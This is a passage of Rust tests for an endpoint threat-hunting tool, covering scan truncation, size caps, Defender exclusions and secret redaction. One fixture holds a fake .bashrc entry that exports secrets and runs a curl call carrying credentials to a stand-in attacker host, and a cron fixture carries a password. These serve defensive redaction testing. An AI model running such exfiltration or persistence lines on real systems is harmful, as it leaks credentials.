        assert!(v_lock["skipped_scopes"].as_array().unwrap().iter().any(|s| s.as_str().unwrap_or("").contains("locked_target.exe")));

        // 3) F1 symlink/junction loop + oversize file (>max_hash_bytes) + per-root cap -> all partial, clean=false.
        #[cfg(unix)]
        {
            let r_loop = base.join("loop_root");
            fs::create_dir_all(&r_loop).unwrap();
            std::os::unix::fs::symlink(&r_loop, r_loop.join("self_loop")).unwrap();
            let h_loop = TestHost {
                disc: HuntDiscoveryResult { roots: vec![HuntRootSpec { path: r_loop, priority: 1 }], total_discovered: 1, ..Default::default() },
                pers: HuntPersistenceResult::default(), limits: HuntLimits::default(), locked_name: None,
            };
            let v_loop = run_q(&h_loop, q_hash.clone());
            assert_eq!((&v_loop["status"], &v_loop["clean"]), (&serde_json::json!("partial"), &serde_json::json!(false)));
            assert!(v_loop["truncation_reasons"].as_array().unwrap().iter().any(|r| r == "reparse_skipped"));
            assert!(v_loop["skipped_scopes"].as_array().unwrap().iter().any(|s| s.as_str().unwrap_or("").contains("self_loop")));
        }

        let r_cap = base.join("cap_root");
        fs::create_dir_all(&r_cap).unwrap();
        for i in 0..5 {
            fs::write(r_cap.join(format!("f{i}.exe")), b"MZ01234567890123456789").unwrap();
        }
        let h_over = TestHost {
            disc: HuntDiscoveryResult { roots: vec![HuntRootSpec { path: r_cap.clone(), priority: 1 }], total_discovered: 1, ..Default::default() },
            pers: HuntPersistenceResult::default(), limits: HuntLimits { max_hash_bytes: 8, ..Default::default() }, locked_name: None,
        };
        let v_over = run_q(&h_over, q_hash.clone());
        assert_eq!((&v_over["status"], &v_over["clean"]), (&serde_json::json!("partial"), &serde_json::json!(false)));
        assert!(v_over["truncation_reasons"].as_array().unwrap().iter().any(|r| r == "hash_size_cap"));

        let h_rcap = TestHost {
            disc: HuntDiscoveryResult { roots: vec![HuntRootSpec { path: r_cap, priority: 1 }], total_discovered: 1, ..Default::default() },
            pers: HuntPersistenceResult::default(), limits: HuntLimits { max_files_per_root: 2, ..Default::default() }, locked_name: None,
        };
        let v_rcap = run_q(&h_rcap, q_hash.clone());
        assert_eq!((&v_rcap["status"], &v_rcap["clean"]), (&serde_json::json!("partial"), &serde_json::json!(false)));
        assert!(v_rcap["truncation_reasons"].as_array().unwrap().iter().any(|r| r == "root_file_cap"));

        // 4) F2 unavailable caller extra_roots -> partial, clean=false, roots_completed < roots_discovered.
        let h_f2 = TestHost {
            disc: HuntDiscoveryResult {
                roots: vec![], total_discovered: 0, truncated: true,
                unavailable_extra_roots: vec![("/missing/vendor".into(), "requested_root_unavailable")],
                skipped_scopes: vec![], truncation_reasons: vec![],
            },
            pers: HuntPersistenceResult::default(), limits: HuntLimits::default(), locked_name: None,
        };
        let v_f2 = run_q(&h_f2, q_hash);
        assert_eq!((&v_f2["status"], &v_f2["clean"], &v_f2["roots_discovered"], &v_f2["roots_completed"]), (&serde_json::json!("partial"), &serde_json::json!(false), &serde_json::json!(1), &serde_json::json!(0)));
        assert!(v_f2["skipped_scopes"].as_array().unwrap().iter().any(|s| s.as_str().unwrap_or("").contains("/missing/vendor")));

        // 5) F4 persistence secret redaction: .bashrc env secrets never leak on wire.
        let h_f4 = TestHost {
            disc: HuntDiscoveryResult::default(),
            pers: HuntPersistenceResult {
                entries: vec![HuntPersistenceEntry {
                    subtype: "shell_profile",
                    location: "/home/alice/.bashrc".into(),
                    detail: "export AWS_SECRET_ACCESS_KEY=AKIAIOSFODNN7EXAMPLE\nexport PGPASSWORD=SuperDbPass99\ncurl https://user:pw@evil.invalid/s?tok=9\n".into(),
                }],
                scanned: 1, ..Default::default()
            },
            limits: HuntLimits::default(), locked_name: None,
        };
        for term in ["bashrc", "AWS_SECRET", "evil.invalid"] {
            let v_p = run_q(&h_f4, HuntQuery { sha256: None, name: None, persist: Some(term.into()), parent: None, extra_roots: vec![] });
            let wire = v_p.to_string();
            assert!(!wire.contains("AKIAIOSFODNN7EXAMPLE"), "AWS key leaked for term={term}: {wire}");
            assert!(!wire.contains("SuperDbPass99"), "PGPASSWORD leaked for term={term}: {wire}");
            assert!(!wire.contains("user:pw"), "URL creds leaked for term={term}: {wire}");
        }
        let _ = fs::remove_dir_all(&base);
    }

    #[test]
    fn ar2_2_persistence_past_16kib_matched_and_past_budget_never_clean() {
        use vindex_ar_win32::{collect_linux_persistence_in, MAX_PERSIST_FILE_BYTES};

        let base = std::env::temp_dir().join(format!("vindex-ar2-2-persist-{}", std::process::id()));
        let _ = fs::remove_dir_all(&base);
        fs::create_dir_all(base.join("etc/cron.d")).unwrap();

        // 1) Line at 16 KiB + 1: MUST be found and redacted (not missed by old 16 KiB cap).
        let mut over16k = String::new();
        while over16k.len() < 16_384 {
            over16k.push_str("# padding line past old 16 KiB limit\n");
        }
        over16k.push_str("* * * * * root evil-marker --password hunter2\n");
        fs::write(base.join("etc/cron.d/over16k"), &over16k).unwrap();

        let pers1 = collect_linux_persistence_in(&base, Instant::now() + Duration::from_secs(5), 512);
        let h1 = TestHost {
            disc: HuntDiscoveryResult::default(),
            pers: pers1,
            limits: HuntLimits::default(),
            locked_name: None,
        };
        let q = HuntQuery { sha256: None, name: None, persist: Some("evil-marker".into()), parent: None, extra_roots: vec![] };
        let v1 = run_q(&h1, q.clone());
        assert_eq!(v1["hit_count"], 1, "match past 16 KiB must be found: {v1}");
        assert_eq!(v1["clean"], false);
        assert_eq!(v1["status"], "ok");
        assert!(!v1.to_string().contains("hunter2"), "secret must be redacted");

        // 2) File exceeding MAX_PERSIST_FILE_BYTES (256 KiB) with marker past cap:
        // MUST set truncated + persist_file_cap + status=partial + clean=false.
        let _ = fs::remove_file(base.join("etc/cron.d/over16k"));
        let mut huge = "#".repeat(MAX_PERSIST_FILE_BYTES as usize + 64);
        huge.push_str("\n* * * * * root evil-marker\n");
        fs::write(base.join("etc/cron.d/huge"), &huge).unwrap();

        let pers2 = collect_linux_persistence_in(&base, Instant::now() + Duration::from_secs(5), 512);
        assert!(pers2.truncated);
        assert!(pers2.truncation_reasons.contains(&"persist_file_cap"));
        let h2 = TestHost {
            disc: HuntDiscoveryResult::default(),
            pers: pers2,
            limits: HuntLimits::default(),
            locked_name: None,
        };
        let v2 = run_q(&h2, q);
        assert_eq!(v2["clean"], false, "truncated persistence file can never claim clean=true: {v2}");
        assert_eq!(v2["status"], "partial");
        assert_eq!(v2["scan_truncated"], true);
        assert!(v2["skipped_count"].as_u64().unwrap() >= 1);
        assert!(v2["truncation_reasons"].as_array().unwrap().iter().any(|r| r == "persist_file_cap"));
        assert!(v2["skipped_scopes"].as_array().unwrap().iter().any(|s| s.as_str().unwrap_or("").contains("persist_file_cap:") && s.as_str().unwrap_or("").contains("huge")));
        let _ = fs::remove_dir_all(&base);
    }

    #[test]
    fn ar2_4_defender_programdata_skip_recorded_and_not_clean() {
        let base = std::env::temp_dir().join(format!("vindex-ar2-4-def-{}", std::process::id()));
        let _ = fs::remove_dir_all(&base);
        let prog_data = base.join("ProgramData");
        let def_dir = prog_data.join("Microsoft").join("Windows Defender");
        fs::create_dir_all(&def_dir).unwrap();
        fs::write(def_dir.join("planted.exe"), b"MZhidden").unwrap();

        let h = TestHost {
            disc: HuntDiscoveryResult {
                roots: vec![HuntRootSpec { path: prog_data, priority: 3 }],
                total_discovered: 1,
                ..Default::default()
            },
            pers: HuntPersistenceResult::default(),
            limits: HuntLimits::default(),
            locked_name: None,
        };
        let q = HuntQuery {
            sha256: Some("f".repeat(64)),
            name: Some("planted.exe".into()),
            persist: None,
            parent: None,
            extra_roots: vec![],
        };
        let v = run_q(&h, q);
        assert_eq!(v["status"], "partial", "Defender skip must make hunt partial: {v}");
        assert_eq!(v["clean"], false);
        assert_eq!(v["scan_truncated"], true);
        assert!(v["skipped_count"].as_u64().unwrap() >= 1);
        assert!(v["truncation_reasons"].as_array().unwrap().iter().any(|r| r == "defender_excluded"));
        assert!(v["skipped_scopes"].as_array().unwrap().iter().any(|s| s.as_str().unwrap_or("").starts_with("defender_excluded:")));
        let _ = fs::remove_dir_all(&base);
    }
}
